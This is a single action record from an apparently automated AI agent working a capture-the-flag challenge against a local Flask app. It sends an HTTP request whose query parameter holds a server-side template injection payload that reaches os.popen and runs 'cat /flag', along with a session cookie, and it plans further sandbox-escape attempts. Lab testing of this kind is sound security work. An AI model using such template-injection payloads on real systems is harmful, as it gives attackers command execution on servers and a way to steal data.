# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试request.environ.__class__链绕过沙箱读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试url_for或get_flashed_messages等Flask全局函数链","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"flag","method":"GET","query-params":"error_type={{request.environ.__class__.__init__.__globals__.os.popen('cat /flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"尝试request.environ.__class__链绕过沙箱读取flag","identifier":"ssti_rce_request_environ_popen","next_movements":[{"id":"ssti_rce_iterate","op":"doing"}]}
```

